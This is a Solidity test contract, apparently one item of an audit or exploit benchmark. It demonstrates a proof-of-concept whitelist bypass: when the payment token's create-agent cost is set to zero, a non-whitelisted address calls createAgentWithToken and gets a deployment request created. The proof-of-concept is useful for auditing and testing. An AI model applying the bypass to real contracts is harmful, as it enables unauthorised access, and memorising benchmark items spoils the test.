// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_201_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xB0B);
        bytes32 pid = keccak256("whitelist-bypass-zero-cost-project");

        // Admin configures the payment token with a zero create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentViaZeroCostToken", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: a non-whitelisted user created an agent/deployment request.
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment request created for attacker"
        );
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should still not be whitelisted");
    }
}
